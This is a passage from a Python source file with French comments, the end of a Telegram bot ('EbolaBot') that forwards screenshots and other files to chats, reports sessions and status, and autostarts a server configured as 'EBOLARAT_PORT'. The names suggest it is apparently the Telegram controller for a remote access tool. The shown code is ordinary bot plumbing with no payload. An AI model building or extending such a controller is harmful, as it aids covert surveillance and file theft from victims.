            if (kind_lower in ("image", "screenshot")
                    and ext in (".jpg", ".jpeg", ".png")
                    and p.stat().st_size <= PHOTO_SAFE_BYTES):
                try:
                    await self._retry_call(_photo)
                except BadRequest:
                    await self._retry_call(_document)
            elif kind_lower == "video" and playable:
                try:
                    await self._retry_call(_video)
                except BadRequest:
                    await self._retry_call(_document)
            elif (kind_lower == "audio" and not split
                  and p.stat().st_size <= self.config.max_upload_bytes):
                try:
                    await self._retry_call(_audio)
                except BadRequest:
                    await self._retry_call(_document)
            else:
                await self._retry_call(_document)
        except Exception as e:
            LOG.warning("Envoi fichier %s vers chat %s echoue: %s", p.name, chat_id, e)
            try:
                await bot.send_message(chat_id=chat_id,
                                       text=f"❌ Envoi de {p.name} impossible: {e}")
            except Exception:
                pass

    async def on_error(self, update, context):
        err = context.error
        if isinstance(err, (TimedOut, NetworkError, RetryAfter)):
            # coupure/reseau Telegram : PTB continue le polling, on log court
            LOG.warning("Erreur reseau Telegram ignoree: %s: %s",
                        err.__class__.__name__, err)
        else:
            LOG.error("Erreur PTB", exc_info=err)

    # --- post init / arret --------------------------------------------------
    async def post_init(self, application):
        self.app = application
        self.loop = asyncio.get_running_loop()
        self.queue = asyncio.Queue()
        application.create_task(self.event_dispatcher(application))
        try:
            me = await application.bot.get_me()
            LOG.info("Bot Telegram actif: @%s (admins=%s)", me.username,
                     sorted(self.config.admin_ids))
        except Exception as e:
            LOG.warning("get_me: %s", e)
        if self.config.autostart:
            ok, msg = await asyncio.to_thread(self.control.start)
            LOG.info("Autostart serveur: %s", msg)
            if not ok:
                LOG.error(msg)

    async def post_shutdown(self, application):
        try:
            if self.control.running:
                await asyncio.to_thread(self.control.stop)
        except Exception:
            pass


# ===========================================================================
# Entree
# ===========================================================================
def main():
    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s [%(levelname)s] %(name)s: %(message)s")
    logging.getLogger("httpx").setLevel(logging.WARNING)
    try:
        if hasattr(sys.stdout, "reconfigure"):
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
            sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    if "--check" in sys.argv:
        try:
            cfg = load_config()
        except ValueError as e:
            print(f"[ERREUR] {e}")
            return 1
        print(f"[OK] token présent, admins={sorted(cfg.admin_ids)}, "
              f"serveur={cfg.host}:{cfg.port}, max_upload={cfg.max_upload_bytes} octets, "
              f"autostart={cfg.autostart}")
        return 0
    try:
        config = load_config()
    except ValueError as e:
        print(f"[ERREUR] {e}")
        print("\nExemple de fichier .env :")
        print("TELEGRAM_BOT_TOKEN=123456789:AA...")
        print("TELEGRAM_ADMIN_IDS=123456789")
        print("EBOLARAT_PORT=3389")
        print("EBOLARAT_AUTOSTART=1")
        return 1
    bot = EbolaBot(config)
    builder = (ApplicationBuilder().token(config.token)
               .post_init(bot.post_init).post_shutdown(bot.post_shutdown)
               .connect_timeout(10).read_timeout(30)
               .write_timeout(120).pool_timeout(5))
    if config.proxy_url:
        builder = builder.proxy(config.proxy_url)
        LOG.info("Proxy Telegram configure: %s", config.proxy_url)
    app = builder.build()
    app.add_handler(CommandHandler(["start", "menu"], bot.cmd_start))
    app.add_handler(CommandHandler("status", bot.cmd_status))
    app.add_handler(CommandHandler("sessions", bot.cmd_sessions))
    app.add_handler(CommandHandler("help", bot.cmd_help))
    app.add_handler(CallbackQueryHandler(bot.on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, bot.on_text))
    app.add_handler(MessageHandler(filters.COMMAND, bot.cmd_unknown))
    app.add_error_handler(bot.on_error)
    LOG.info("Démarrage du bot Telegram (Ctrl+C pour arrêter)...")
    try:
        app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=False)
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
